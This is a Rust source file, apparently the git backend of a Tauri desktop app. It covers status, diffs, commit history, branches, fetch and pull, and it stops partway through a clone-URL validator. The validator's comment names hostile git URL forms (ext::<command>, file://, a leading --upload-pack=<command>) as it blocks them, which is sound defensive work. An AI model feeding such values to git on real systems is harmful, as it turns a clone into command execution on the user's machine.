// Git — every git interaction Klide makes, all shell-outs with an
// explicit `-C <workspace_root>` (no libgit2). Status/stage/commit for the
// sidebar and Git Review, log/branch/stash for the workbench. Read-only
// data is parsed into the structs below and serialized camelCase for the
// frontend. Everything GitHub-flavored (gh CLI, PRs, avatars) lives in the
// `github` submodule.

pub(crate) mod cmd;
pub(crate) mod github;
pub(crate) mod outcomes;
pub(crate) mod recaps;
mod image_diff;

use std::process::Command;

#[derive(serde::Serialize)]
pub(crate) struct GitFile {
    path: String,
    status: String,
    staged: bool,
}

#[derive(serde::Serialize)]
pub(crate) struct GitStatus {
    branch: String,
    files: Vec<GitFile>,
}

#[derive(serde::Serialize)]
pub(crate) struct GitDiff {
    path: String,
    diff: String,
    additions: usize,
    deletions: usize,
    #[serde(skip_serializing_if = "Option::is_none")]
    image: Option<image_diff::ImageDiff>,
}

#[derive(serde::Serialize)]
#[serde(rename_all = "camelCase")]
pub(crate) struct GitBranchDiffFile {
    path: String,
    status: String,
    additions: usize,
    deletions: usize,
}

#[derive(serde::Serialize)]
#[serde(rename_all = "camelCase")]
pub(crate) struct GitBranchDiff {
    base_branch: String,
    branch: String,
    merge_base: String,
    diff: String,
    additions: usize,
    deletions: usize,
    files: Vec<GitBranchDiffFile>,
}

#[derive(serde::Serialize)]
#[serde(rename_all = "camelCase")]
pub(crate) struct GitCommit {
    hash: String,
    short_hash: String,
    subject: String,
    author: String,
    author_email: String,
    /// Seconds since unix epoch.
    timestamp: i64,
    refs: Vec<String>,
}

#[derive(serde::Serialize)]
#[serde(rename_all = "camelCase")]
pub(crate) struct GitBranch {
    name: String,
    is_current: bool,
    is_remote: bool,
    /// Commits ahead of the upstream tracking branch (-).
    ahead: i32,
    /// Commits behind the upstream tracking branch (+).
    behind: i32,
    last_subject: String,
}

#[derive(serde::Serialize)]
#[serde(rename_all = "camelCase")]
pub(crate) struct GitLog {
    branch: String,
    upstream: Option<String>,
    ahead: i32,
    behind: i32,
    /// ISO-8601 timestamp of the last `git fetch`.
    last_fetch_ms: Option<i64>,
    commits: Vec<GitCommit>,
    branches: Vec<GitBranch>,
    /// Newest first (by creator date). Annotated and lightweight alike.
    tags: Vec<GitTag>,
    /// The branch the remote calls HEAD (`origin/HEAD` → `main`), falling
    /// back to a local `main` or `master`. None when neither exists.
    default_branch: Option<String>,
}

#[derive(serde::Serialize)]
#[serde(rename_all = "camelCase")]
pub(crate) struct GitTag {
    name: String,
    /// The tagged commit's subject (an annotated tag's own message would
    /// repeat the release note; the commit is what the row is for).
    subject: String,
    /// Seconds since unix epoch — the tag's creator date, falling back to the
    /// commit date for lightweight tags.
    timestamp: i64,
}

#[derive(serde::Serialize)]
#[serde(rename_all = "camelCase")]
pub(crate) struct GitStash {
    index: u32,
    branch: String,
    message: String,
    /// ISO-8601 timestamp.
    timestamp: i64,
}

/// Run a blocking git/gh shell-out off the main thread. Every command in this
/// module wraps its body in this; the rule and the reasoning live in
/// `blocking.rs`, this is the module-local spelling of that one door.
async fn blocking<T: Send + 'static>(
    f: impl FnOnce() -> Result<T, String> + Send + 'static,
) -> Result<T, String> {
    crate::blocking::run(f).await
}

/// `git` pointed at `workspace_root`, through the one launcher ([`cmd::git`])
/// that keeps a repository's config from starting programs nobody approved.
fn git_in(workspace_root: &str) -> Result<Command, String> {
    cmd::git_in(workspace_root)
}

/// A git action — through [`cmd::git_action`], so a restricted folder is
/// reminded of when this would have run its hooks or Git is paused there.
fn run_git(workspace_root: &str, args: &[&str]) -> Result<(), String> {
    run_action(cmd::git_action(workspace_root, args)?)
}

fn run_action(mut action: Command) -> Result<(), String> {
    let output = action.output()
        .map_err(|e| format!("Failed to run git: {e}"))?;

    if output.status.success() {
        Ok(())
    } else {
        Err(String::from_utf8_lossy(&output.stderr).trim().to_string())
    }
}

pub(crate) fn git_output(workspace_root: &str, args: &[&str]) -> Result<String, String> {
    let output = git_in(workspace_root)?
        .args(args)
        .output()
        .map_err(|e| format!("Failed to run git: {e}"))?;

    if output.status.success() {
        Ok(String::from_utf8_lossy(&output.stdout).to_string())
    } else {
        Err(String::from_utf8_lossy(&output.stderr).trim().to_string())
    }
}

fn count_diff_lines(diff: &str) -> (usize, usize) {
    let mut additions = 0;
    let mut deletions = 0;

    for line in diff.lines() {
        if line.starts_with("+++") || line.starts_with("---") {
            continue;
        }
        if line.starts_with('+') {
            additions += 1;
        } else if line.starts_with('-') {
            deletions += 1;
        }
    }

    (additions, deletions)
}

#[tauri::command]
pub(crate) async fn git_status(workspace_root: String) -> Result<GitStatus, String> {
    blocking(move || {
        let output = git_in(&workspace_root)?
            .args(["status", "--short", "--branch"])
            .output()
            .map_err(|e| format!("Failed to run git: {e}"))?;

        if !output.status.success() {
            return Err(String::from_utf8_lossy(&output.stderr).trim().to_string());
        }

        let stdout = String::from_utf8_lossy(&output.stdout);
        let mut branch = "unknown".to_string();
        let mut files = Vec::new();

        for line in stdout.lines() {
            if let Some(rest) = line.strip_prefix("## ") {
                branch = rest.split("...").next().unwrap_or(rest).trim().to_string();
                continue;
            }

            if line.len() < 4 {
                continue;
            }

            let staged = &line[0..1] != " " && &line[0..1] != "?";
            let status = line[0..2].trim().to_string();
            let path = line[3..].trim().to_string();
            files.push(GitFile {
                path,
                status,
                staged,
            });
        }

        Ok(GitStatus { branch, files })
    })
    .await
}

#[tauri::command]
pub(crate) async fn git_stage(workspace_root: String, path: String) -> Result<(), String> {
    blocking(move || run_git(&workspace_root, &["add", "--", &path])).await
}

#[tauri::command]
pub(crate) async fn git_unstage(workspace_root: String, path: String) -> Result<(), String> {
    blocking(move || run_git(&workspace_root, &["restore", "--staged", "--", &path])).await
}

#[derive(serde::Deserialize)]
pub(crate) struct CommitAuthor {
    name: String,
    email: String,
}

// A space changes the author for this explicit commit only. Leave the user's
// repository, global config and any other running Git processes alone.
fn commit_as(root: &str, message: &str, author: Option<CommitAuthor>) -> Result<(), String> {
    let mut command = cmd::git_action(root, &["commit", "-m", message])?;
    if let Some(author) = author {
        for (field, value) in [("NAME", author.name), ("EMAIL", author.email)] {
            if value.trim().is_empty() || value.contains(['<', '>']) || value.chars().any(char::is_control) {
                return Err("Check the commit name and email in your space.".into());
            }
            command.env(format!("GIT_AUTHOR_{field}"), value.trim());
            command.env(format!("GIT_COMMITTER_{field}"), value.trim());
        }
    }
    run_action(command)
}

#[tauri::command]
pub(crate) async fn git_commit(workspace_root: String, message: String, author: Option<CommitAuthor>) -> Result<(), String> {
    blocking(move || {
        let trimmed = message.trim();
        if trimmed.is_empty() {
            return Err("Commit message cannot be empty".to_string());
        }
        commit_as(&workspace_root, trimmed, author)
    })
    .await
}

/// A git-shaped diff for an UNTRACKED file (plain `git diff` shows nothing for
/// those). The `@@ -0,0 +1,N @@` hunk header is load-bearing: the frontend's
/// diff parser derives line numbers from it, and line comments anchor to those
/// numbers — without it every row parses as line 0.
fn synthesize_new_file_diff(path: &str, content: &str) -> String {
    let mut out = format!(
        "diff --git a/{path} b/{path}\nnew file mode 100644\n--- /dev/null\n+++ b/{path}\n"
    );
    let line_count = content.lines().count();
    if line_count > 0 {
        out.push_str(&format!("@@ -0,0 +1,{line_count} @@\n"));
        for line in content.lines() {
            out.push('+');
            out.push_str(line);
            out.push('\n');
        }
    }
    out
}

#[tauri::command]
pub(crate) async fn git_diff(
    workspace_root: String,
    path: String,
    staged: bool,
) -> Result<GitDiff, String> {
    blocking(move || file_diff(&workspace_root, path, staged)).await
}

fn file_diff(workspace_root: &str, path: String, staged: bool) -> Result<GitDiff, String> {
    if is_image(&path) {
        let image = image_diff::load(workspace_root, &path, staged)?;
        return Ok(GitDiff { path, diff: String::new(), additions: 0, deletions: 0, image: Some(image) });
    }
    let diff = if staged {
        git_output(workspace_root, &["diff", "--cached", "--", &path])?
    } else {
        git_output(workspace_root, &["diff", "--", &path])?
    };
    let diff = if diff.trim().is_empty() && !staged && untracked(workspace_root, &[&path])?.contains(&path) {
        new_file_diff(workspace_root, &path)?
    } else {
        diff
    };
    Ok(text_diff(path, diff))
}

fn is_image(path: &str) -> bool {
    crate::mime_for_path(path).starts_with("image/")
}

fn text_diff(path: String, diff: String) -> GitDiff {
    let (additions, deletions) = count_diff_lines(&diff);
    GitDiff { path, diff, additions, deletions, image: None }
}

fn new_file_diff(workspace_root: &str, path: &str) -> Result<String, String> {
    let content = std::fs::read_to_string(std::path::Path::new(workspace_root).join(path))
        .map_err(|e| format!("Unable to read untracked file: {e}"))?;
    Ok(synthesize_new_file_diff(path, &content))
}

/// Which of `paths` git does not track (and does not ignore).
fn untracked(workspace_root: &str, paths: &[&str]) -> Result<std::collections::HashSet<String>, String> {
    let mut args = vec!["--literal-pathspecs", "ls-files", "--others", "--exclude-standard", "-z", "--"];
    args.extend(paths);
    Ok(git_output(workspace_root, &args)?.split_terminator('\0').map(str::to_string).collect())
}

/// A section's diffs, and the files whose diff could not be had.
#[derive(serde::Serialize)]
pub(crate) struct GitDiffs {
    diffs: Vec<GitDiff>,
    failed: Vec<GitDiffFailure>,
}

#[derive(serde::Serialize)]
pub(crate) struct GitDiffFailure {
    path: String,
    error: String,
}

/// Every diff of one Git Review section, in the order asked for. One process
/// for the lot: a process per file took over a second for 200 files.
#[tauri::command]
pub(crate) async fn git_diffs(
    workspace_root: String,
    paths: Vec<String>,
    staged: bool,
) -> Result<GitDiffs, String> {
    blocking(move || {
        let mut together = std::collections::HashMap::new();
        let text: Vec<&str> = paths.iter().map(String::as_str).filter(|p| !is_image(p)).collect();
        // Well under the system's limit on a command line's length.
        for group in text.chunks(400) {
            together.extend(diffs_together(&workspace_root, group, staged).unwrap_or_default());
        }
        // Images, and whatever the shared answer leaves out, are asked for one
        // by one: a few at a time, as each takes a process and its files.
        let alone: Vec<&String> = paths.iter().filter(|p| !together.contains_key(*p)).collect();
        let next = std::sync::atomic::AtomicUsize::new(0);
        let mut apart: std::collections::HashMap<&String, Result<GitDiff, String>> = std::thread::scope(|scope| {
            let workers: Vec<_> = (0..alone.len().min(8))
                .map(|_| scope.spawn(|| {
                    let mut done = Vec::new();
                    while let Some(path) = alone.get(next.fetch_add(1, std::sync::atomic::Ordering::Relaxed)) {
                        done.push((*path, file_diff(&workspace_root, path.to_string(), staged)));
                    }
                    done
                }))
                .collect();
            workers.into_iter().flat_map(|w| w.join().unwrap_or_else(|panic| std::panic::resume_unwind(panic))).collect()
        });
        let mut out = GitDiffs { diffs: Vec::new(), failed: Vec::new() };
        for path in &paths {
            match (together.remove(path), apart.remove(path)) {
                (Some(diff), _) => out.diffs.push(text_diff(path.clone(), diff)),
                (None, Some(Ok(diff))) => out.diffs.push(diff),
                (None, Some(Err(error))) => out.failed.push(GitDiffFailure { path: path.clone(), error }),
                (None, None) => {}
            }
        }
        Ok(out)
    })
    .await
}

/// The diffs of `paths` from one `git diff`, by path. Empty when its files
/// can't be told apart for certain (a conflict, a diff driver of the person's
/// own, a file that changed between the two questions).
fn diffs_together(
    workspace_root: &str,
    paths: &[&str],
    staged: bool,
) -> Result<std::collections::HashMap<String, String>, String> {
    let mut out = std::collections::HashMap::new();
    if paths.len() < 2 {
        return Ok(out);
    }
    // A single file's diff never shows a rename, so this one doesn't either.
    let ask = |extra: &[&str]| {
        let mut args = vec!["--literal-pathspecs", "diff", "--no-renames"];
        if staged {
            args.push("--cached");
        }
        args.extend(extra);
        args.push("--");
        args.extend(paths);
        git_output(workspace_root, &args)
    };
    let (names, patch) = std::thread::scope(|scope| {
        let names = scope.spawn(|| ask(&["--name-only", "-z"]));
        let patch = ask(&[]);
        (names.join().unwrap_or_else(|panic| std::panic::resume_unwind(panic)), patch)
    });
    let (names, patch) = (names?, patch?);
    let names: Vec<&str> = names.split_terminator('\0').collect();
    let blocks = file_blocks(&patch);
    let paired = names.len() == blocks.len()
        && names.iter().zip(&blocks).all(|(name, block)| {
            // A name git quotes in the header is matched by its place alone.
            let header = block.lines().next().unwrap_or_default();
            header.ends_with(name) || header.ends_with('"')
        });
    if !paired {
        return Ok(out);
    }
    for (name, block) in names.iter().zip(blocks) {
        out.insert(name.to_string(), block.to_string());
    }
    if !staged {
        let unchanged: Vec<&str> = paths.iter().copied().filter(|p| !out.contains_key(*p)).collect();
        if !unchanged.is_empty() {
            for path in untracked(workspace_root, &unchanged)? {
                if let Ok(diff) = new_file_diff(workspace_root, &path) {
                    out.insert(path, diff);
                }
            }
        }
    }
    Ok(out)
}

/// A patch cut at its `diff --git` lines. Every line of a file's content
/// carries a prefix, so one that opens with `diff --git` is always a header.
fn file_blocks(patch: &str) -> Vec<&str> {
    let mut starts: Vec<usize> = patch.match_indices("\ndiff --git ").map(|(at, _)| at + 1).collect();
    if patch.starts_with("diff --git ") {
        starts.insert(0, 0);
    } else if !patch.is_empty() {
        return Vec::new();
    }
    let ends = starts.iter().skip(1).copied().chain([patch.len()]);
    starts.iter().zip(ends).map(|(&start, end)| &patch[start..end]).collect()
}

#[tauri::command]
pub(crate) async fn git_branch_diff(
    workspace_root: String,
    branch: String,
    base_branch: Option<String>,
) -> Result<GitBranchDiff, String> {
    blocking(move || {
        let branch = branch.trim();
        if branch.is_empty() {
            return Err("Branch to compare is required".to_string());
        }
        // Base resolution: explicit caller choice → the fork point recorded at
        // branch creation (`branch.<name>.base`, written by git_worktree_add) →
        // the current checkout as a last guess. The recorded base is what makes
        // a worktree run diff against what it actually forked from, not
        // whatever branch the main checkout happens to be on today.
        let base_branch = match base_branch {
            Some(base) if !base.trim().is_empty() => base.trim().to_string(),
            _ => {
                let recorded = git_output(
                    &workspace_root,
                    &["config", "--get", &format!("branch.{branch}.base")],
                )
                .map(|s| s.trim().to_string())
                .unwrap_or_default();
                if !recorded.is_empty() {
                    recorded
                } else {
                    let current = git_output(&workspace_root, &["branch", "--show-current"])?;
                    let current = current.trim();
                    if current.is_empty() {
                        return Err(
                            "Current checkout is detached; choose a base branch first.".to_string()
                        );
                    }
                    current.to_string()
                }
            }
        };

        let merge_base = git_output(&workspace_root, &["merge-base", &base_branch, branch])?;
        let merge_base = merge_base.trim().to_string();
        if merge_base.is_empty() {
            return Err(format!(
                "No merge base found between {base_branch} and {branch}."
            ));
        }

        let range = format!("{merge_base}..{branch}");
        let diff = git_output(&workspace_root, &["diff", "--find-renames", &range])?;
        let (additions, deletions) = count_diff_lines(&diff);

        let numstat = git_output(&workspace_root, &["diff", "--numstat", &range])?;
        let name_status = git_output(&workspace_root, &["diff", "--name-status", &range])?;
        let mut statuses = std::collections::HashMap::<String, String>::new();
        for line in name_status.lines() {
            let mut parts = line.split('\t');
            let Some(status) = parts.next() else { continue };
            let path = if status.starts_with('R') || status.starts_with('C') {
                let _old = parts.next();
                parts.next()
            } else {
                parts.next()
            };
            if let Some(path) = path {
                statuses.insert(path.to_string(), status.to_string());
            }
        }

        let mut files = Vec::new();
        for line in numstat.lines() {
            let mut parts = line.split('\t');
            let Some(adds) = parts.next() else { continue };
            let Some(dels) = parts.next() else { continue };
            let path = parts.collect::<Vec<_>>().join("\t");
            if path.is_empty() {
                continue;
            }
            files.push(GitBranchDiffFile {
                status: statuses
                    .get(&path)
                    .cloned()
                    .unwrap_or_else(|| "M".to_string()),
                additions: adds.parse::<usize>().unwrap_or(0),
                deletions: dels.parse::<usize>().unwrap_or(0),
                path,
            });
        }

        Ok(GitBranchDiff {
            base_branch,
            branch: branch.to_string(),
            merge_base,
            diff,
            additions,
            deletions,
            files,
        })
    })
    .await
}

// -----------------------------------------------------------------------------
// Git Review — full-window view: history, branches, sync, stash, PRs.
// -----------------------------------------------------------------------------

fn parse_porcelain_timestamp(s: &str) -> i64 {
    // `git log --format=%ct` returns a unix timestamp in seconds.
    s.trim().parse::<i64>().unwrap_or(0)
}

fn parse_rev_list_ahead_behind(raw: &str) -> (i32, i32) {
    let mut it = raw.split_whitespace();
    let behind = it.next().and_then(|n| n.parse().ok()).unwrap_or(0);
    let ahead = it.next().and_then(|n| n.parse().ok()).unwrap_or(0);
    (ahead, behind)
}

fn parse_tracking_ahead_behind(raw: &str) -> (i32, i32) {
    let mut ahead = 0;
    let mut behind = 0;
    for part in raw.split(',').map(str::trim) {
        if let Some(n) = part.strip_prefix("ahead ") {
            ahead = n.parse().unwrap_or(0);
        } else if let Some(n) = part.strip_prefix("behind ") {
            behind = n.parse().unwrap_or(0);
        }
    }
    (ahead, behind)
}

fn ahead_behind_for_ref(workspace_root: &str, upstream: &str, reference: &str) -> (i32, i32) {
    if upstream.is_empty() || reference.is_empty() {
        return (0, 0);
    }
    let range = format!("{upstream}...{reference}");
    git_output(
        workspace_root,
        &["rev-list", "--left-right", "--count", &range],
    )
    .map(|raw| parse_rev_list_ahead_behind(&raw))
    .unwrap_or((0, 0))
}

fn resolve_git_log(workspace_root: &str, limit: usize) -> Result<GitLog, String> {
    // Branches — current, local, remote. Keep this format conservative: older
    // Git builds do not support `%(ahead:integer)` / `%(behind:integer)`.
    let branch_out = git_output(
        workspace_root,
        &[
            "for-each-ref",
            "--format=%(HEAD)%00%(refname)%00%(refname:short)%00%(upstream:short)%00%(upstream:track,nobracket)%00%(subject)",
            "refs/heads",
            "refs/remotes",
        ],
    )?;
    let mut branches: Vec<GitBranch> = Vec::new();
    for line in branch_out.lines() {
        if line.is_empty() {
            continue;
        }
        let parts: Vec<&str> = line.split('\0').collect();
        if parts.len() < 6 {
            continue;
        }
        let is_current = parts[0] == "*";
        let refname = parts[1];
        if refname.starts_with("refs/remotes/") && refname.ends_with("/HEAD") {
            continue;
        }
        let name = parts[2].to_string();
        // Skip the HEAD remote pointer (e.g. "origin/main" pointing to where
        // origin/main currently is on the remote); the user wants real refs.
        let is_remote = refname.starts_with("refs/remotes/");
        let tracking = parts[4].trim();
        let (ahead, behind) = if is_remote {
            (0, 0)
        } else {
            parse_tracking_ahead_behind(tracking)
        };
        branches.push(GitBranch {
            name,
            is_current,
            is_remote,
            ahead,
            behind,
            last_subject: parts[5].to_string(),
        });
    }
    let default_branch = git_output(
        workspace_root,
        &["symbolic-ref", "--short", "refs/remotes/origin/HEAD"],
    )
    .ok()
    .map(|s| s.trim().to_string())
    .and_then(|s| s.split_once('/').map(|(_, b)| b.to_string()))
    .filter(|s| !s.is_empty())
    .or_else(|| {
        ["main", "master"]
            .iter()
            .find(|c| branches.iter().any(|b| !b.is_remote && b.name == **c))
            .map(|c| c.to_string())
    });

    // Local branches first, then remotes — but keep the current branch pinned
    // at the very top of the local group.
    branches.sort_by(|a, b| {
        b.is_current
            .cmp(&a.is_current)
            .then(a.is_remote.cmp(&b.is_remote))
            .then(a.name.cmp(&b.name))
    });

    // Tags — newest first. `%(*subject)` is the tagged commit's subject for an
    // annotated tag (the `*` dereferences to the object); a lightweight tag
    // has no tag object, so `%(subject)` already is the commit's.
    let tag_out = git_output(
        workspace_root,
        &[
            "for-each-ref",
            "--sort=-creatordate",
            "--format=%(refname:short)%00%(creatordate:unix)%00%(*subject)%00%(subject)",
            "refs/tags",
        ],
    )?;
    let tags: Vec<GitTag> = tag_out
        .lines()
        .filter(|line| !line.is_empty())
        .filter_map(|line| {
            let parts: Vec<&str> = line.split('\0').collect();
            if parts.len() < 4 {
                return None;
            }
            let subject = if parts[2].is_empty() { parts[3] } else { parts[2] };
            Some(GitTag {
                name: parts[0].to_string(),
                timestamp: parse_porcelain_timestamp(parts[1]),
                subject: subject.to_string(),
            })
        })
        .collect();

    // Commits — use a custom format so we can pull refs (tags, branch tips) in
    // the same pass.
    let log_out = git_output(
        workspace_root,
        &[
            "log",
            &format!("-n{limit}"),
            "--date=unix",
            "--decorate=short",
            "--format=%H%x00%h%x00%s%x00%an%x00%ae%x00%ct%x00%d",
        ],
    )?;
    let mut commits: Vec<GitCommit> = Vec::new();
    for line in log_out.lines() {
        if line.is_empty() {
            continue;
        }
        let parts: Vec<&str> = line.split('\0').collect();
        if parts.len() < 7 {
            continue;
        }
        // The decorate field looks like " (HEAD -> main, origin/main, tag: v1)"
        // — strip the parens and the leading "HEAD ->" marker, then split on
        // commas and trim. Filter to refs that are real names.
        let refs: Vec<String> = parts[6]
            .trim()
            .trim_matches('(')
            .trim_matches(')')
            .split(',')
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty() && s != "HEAD")
            .collect();
        commits.push(GitCommit {
            hash: parts[0].to_string(),
            short_hash: parts[1].to_string(),
            subject: parts[2].to_string(),
            author: parts[3].to_string(),
            author_email: parts[4].to_string(),
            timestamp: parse_porcelain_timestamp(parts[5]),
            refs,
        });
    }

    // Current branch + upstream.
    let branch = git_output(workspace_root, &["branch", "--show-current"])?;
    let branch = branch.trim().to_string();
    let branch = if branch.is_empty() {
        "HEAD".to_string()
    } else {
        branch
    };
    let upstream = git_output(
        workspace_root,
        &["rev-parse", "--abbrev-ref", "--symbolic-full-name", "@{u}"],
    )
    .ok();
    let upstream = upstream
        .map(|s| s.trim().to_string())
        .filter(|s| !s.is_empty());

    // ahead/behind relative to upstream.
    let (ahead, behind) = match &upstream {
        Some(up) => ahead_behind_for_ref(workspace_root, up, "HEAD"),
        None => (0, 0),
    };

    // Last fetch — use the mtime of .git/FETCH_HEAD. We never write that
    // ourselves; it only ever gets touched by `git fetch`.
    let last_fetch_ms = std::path::Path::new(workspace_root)
        .join(".git")
        .join("FETCH_HEAD")
        .metadata()
        .ok()
        .and_then(|m| m.modified().ok())
        .and_then(|t| t.duration_since(std::time::UNIX_EPOCH).ok())
        .map(|d| d.as_millis() as i64);

    Ok(GitLog {
        branch,
        upstream,
        ahead,
        behind,
        last_fetch_ms,
        commits,
        branches,
        tags,
        default_branch,
    })
}

#[tauri::command]
pub(crate) async fn git_log(
    workspace_root: String,
    limit: Option<usize>,
) -> Result<GitLog, String> {
    blocking(move || {
        let limit = limit.unwrap_or(60).clamp(5, 500);
        resolve_git_log(&workspace_root, limit)
    })
    .await
}

/// One commit in the history graph — like [`GitCommit`] but with parent
/// hashes, which is what lets the frontend lay out branch/merge lanes.
#[derive(serde::Serialize, Debug, PartialEq)]
#[serde(rename_all = "camelCase")]
pub(crate) struct GraphCommit {
    hash: String,
    short_hash: String,
    parents: Vec<String>,
    subject: String,
    author: String,
    /// Drives the author avatar lookup (GitHub noreply / Gravatar).
    author_email: String,
    timestamp: i64,
    /// Decorations on this commit: "HEAD -> main", "origin/main", "tag: v1".
    refs: Vec<String>,
}

fn parse_graph_log(out: &str) -> Vec<GraphCommit> {
    let mut commits = Vec::new();
    for line in out.lines() {
        if line.is_empty() {
            continue;
        }
        let parts: Vec<&str> = line.split('\0').collect();
        if parts.len() < 8 {
            continue;
        }
        let refs: Vec<String> = parts[7]
            .trim()
            .trim_matches('(')
            .trim_matches(')')
            .split(',')
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty() && s != "HEAD")
            .collect();
        commits.push(GraphCommit {
            hash: parts[0].to_string(),
            short_hash: parts[1].to_string(),
            parents: parts[2].split_whitespace().map(str::to_string).collect(),
            subject: parts[3].to_string(),
            author: parts[4].to_string(),
            author_email: parts[5].to_string(),
            timestamp: parse_porcelain_timestamp(parts[6]),
            refs,
        });
    }
    commits
}

/// Commit history across ALL refs in topological order, with parent hashes —
/// the input for the Git Review history graph. `--topo-order` keeps each
/// branch's commits contiguous so the lane layout stays stable.
#[tauri::command]
pub(crate) async fn git_graph(
    workspace_root: String,
    limit: Option<usize>,
) -> Result<Vec<GraphCommit>, String> {
    blocking(move || {
        let limit = limit.unwrap_or(200).clamp(10, 1000);
        let out = git_output(
            &workspace_root,
            &[
                "log",
                "--all",
                "--topo-order",
                &format!("-n{limit}"),
                "--date=unix",
                "--decorate=short",
                "--format=%H%x00%h%x00%P%x00%s%x00%an%x00%ae%x00%ct%x00%d",
            ],
        )?;
        Ok(parse_graph_log(&out))
    })
    .await
}

/// One changed file inside a commit.
#[derive(serde::Serialize, Debug, PartialEq)]
#[serde(rename_all = "camelCase")]
pub(crate) struct CommitFile {
    path: String,
    /// Single-letter git status: M, A, D, R…
    status: String,
    additions: i64,
    deletions: i64,
}

/// Everything the history graph's detail pane shows for one commit.
#[derive(serde::Serialize)]
#[serde(rename_all = "camelCase")]
pub(crate) struct CommitDetails {
    hash: String,
    short_hash: String,
    subject: String,
    /// Commit message body after the subject line; may be empty.
    body: String,
    author: String,
    author_email: String,
    /// Seconds since unix epoch.
    timestamp: i64,
    refs: Vec<String>,
    files: Vec<CommitFile>,
    diff: String,
    additions: usize,
    deletions: usize,
}

/// Zip `--name-status` (status letter + path) with `--numstat` (per-file
/// +/- counts). Both list files in the same diff order, so they merge by
/// index; numstat shows "-" for binary files, which becomes 0.
fn merge_commit_files(name_status: &str, numstat: &str) -> Vec<CommitFile> {
    let counts: Vec<(i64, i64)> = numstat
        .lines()
        .filter(|l| !l.trim().is_empty())
        .map(|l| {
            let mut cols = l.split('\t');
            let add = cols.next().and_then(|c| c.parse().ok()).unwrap_or(0);
            let del = cols.next().and_then(|c| c.parse().ok()).unwrap_or(0);
            (add, del)
        })
        .collect();
    name_status
        .lines()
        .filter(|l| !l.trim().is_empty())
        .enumerate()
        .filter_map(|(i, l)| {
            let mut cols = l.split('\t');
            let status = cols.next()?.trim();
            // Renames carry two paths (old, new) — show the new one.
            let path = cols.next_back()?.trim();
            let (additions, deletions) = counts.get(i).copied().unwrap_or((0, 0));
            Some(CommitFile {
                path: path.to_string(),
                status: status.chars().next().unwrap_or('M').to_string(),
                additions,
                deletions,
            })
        })
        .collect()
}

/// Full detail for one commit: metadata, changed files with counts, and the
/// patch. `-m --first-parent` makes merge commits show their diff against
/// the first parent instead of an (empty) combined diff.
#[tauri::command]
pub(crate) async fn git_commit_details(
    workspace_root: String,
    hash: String,
) -> Result<CommitDetails, String> {
    blocking(move || {
        let meta = git_output(
            &workspace_root,
            &[
                "show",
                "-s",
                "--date=unix",
                "--decorate=short",
                "--format=%H%x00%h%x00%s%x00%an%x00%ae%x00%ct%x00%d%x00%b",
                &hash,
            ],
        )?;
        // %b (the body) goes last because it can span lines; splitn keeps it whole.
        let parts: Vec<&str> = meta.splitn(8, '\0').collect();
        if parts.len() < 8 {
            return Err("Unexpected `git show` output".to_string());
        }
        let refs: Vec<String> = parts[6]
            .trim()
            .trim_matches('(')
            .trim_matches(')')
            .split(',')
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty() && s != "HEAD")
            .collect();

        let show = |extra: &str| {
            git_output(
                &workspace_root,
                &["show", extra, "--format=", "-m", "--first-parent", &hash],
            )
        };
        let name_status = show("--name-status")?;
        let numstat = show("--numstat")?;
        let diff = show("--patch")?;
        let (additions, deletions) = count_diff_lines(&diff);

        Ok(CommitDetails {
            hash: parts[0].to_string(),
            short_hash: parts[1].to_string(),
            subject: parts[2].to_string(),
            body: parts[7].trim().to_string(),
            author: parts[3].to_string(),
            author_email: parts[4].to_string(),
            timestamp: parse_porcelain_timestamp(parts[5]),
            refs,
            files: merge_commit_files(&name_status, &numstat),
            diff,
            additions,
            deletions,
        })
    })
    .await
}

#[tauri::command]
pub(crate) async fn git_checkout_branch(
    workspace_root: String,
    branch: String,
) -> Result<(), String> {
    blocking(move || {
        if branch.is_empty() {
            return Err("Branch name is required".to_string());
        }
        // git would read a name that starts with a dash as an option.
        if branch.starts_with('-') {
            return Err(format!("\"{branch}\" is not a branch name"));
        }
        run_git(&workspace_root, &["checkout", &branch])
    })
    .await
}

#[tauri::command]
pub(crate) async fn git_fetch(
    workspace_root: String,
    remote: Option<String>,
) -> Result<String, String> {
    blocking(move || {
        let remote = remote.unwrap_or_else(|| "--all".to_string());
        // git would read a remote that starts with a dash as an option.
        if remote.starts_with('-') && remote != "--all" {
            return Err(format!("\"{remote}\" is not a remote name"));
        }
        let mut args = vec!["fetch"];
        // `--` ends option parsing, but only for a real remote name — the
        // built-in "--all" must stay an option.
        if remote != "--all" {
            args.push("--");
        }
        args.push(&remote);
        run_git(&workspace_root, &args)?;
        Ok(format!("Fetched {remote}"))
    })
    .await
}

#[tauri::command]
pub(crate) async fn git_pull(workspace_root: String) -> Result<String, String> {
    blocking(move || {
        run_git(&workspace_root, &["pull", "--ff-only"])?;
        Ok("Pulled (fast-forward)".to_string())
    })
    .await
}

/// The folder name git would create when cloning `url`: the last path segment
/// with any trailing `.git` removed.
fn repo_dir_name(url: &str) -> String {
    let trimmed = url.trim().trim_end_matches('/');
    let last = trimmed.rsplit(['/', ':']).next().unwrap_or(trimmed);
    last.trim_end_matches(".git").to_string()
}

/// Create a new project folder named `name` inside `parent_dir`, initialise a
/// git repo, and return the new folder's absolute path. The name is restricted
/// to a single path segment so we never write outside the chosen location.
#[tauri::command]
pub(crate) async fn project_create(parent_dir: String, name: String) -> Result<String, String> {
    blocking(move || {
        let name = name.trim();
        if name.is_empty() {
            return Err("Project name can't be empty".into());
        }
        if name.contains('/') || name.contains('\\') || name == "." || name == ".." {
            return Err("Project name can't contain slashes".into());
        }
        let parent = std::path::Path::new(&parent_dir);
        if !parent.is_dir() {
            return Err("That location isn't a folder".into());
        }
        let target = parent.join(name);
        if target.exists() {
            return Err(format!("\"{name}\" already exists here"));
        }
        std::fs::create_dir(&target).map_err(|e| format!("Couldn't create the folder: {e}"))?;
        // Best-effort `git init` — a missing git binary shouldn't fail the create.
        let _ = run_git(&target.to_string_lossy(), &["init"]);
        Ok(target.to_string_lossy().to_string())
    })
    .await
}

/// Only remote-fetch URL shapes may reach `git clone`. Git also accepts
/// `ext::<command>` (runs an arbitrary program), `file://` (reads any local
/// path), and treats a leading `-` as an option (`--upload-pack=<command>`),
/// so a hostile "URL" is command execution, not just a bad clone.
fn validate_clone_url(url: &str) -> Result<(), String> {
    if url.starts_with('-') {
        return Err("Repository URL can't start with '-'".into());
    }
    let lower = url.to_ascii_lowercase();
    if lower.starts_with("https://") || lower.starts_with("http://") || lower.starts_with("ssh://")
    {
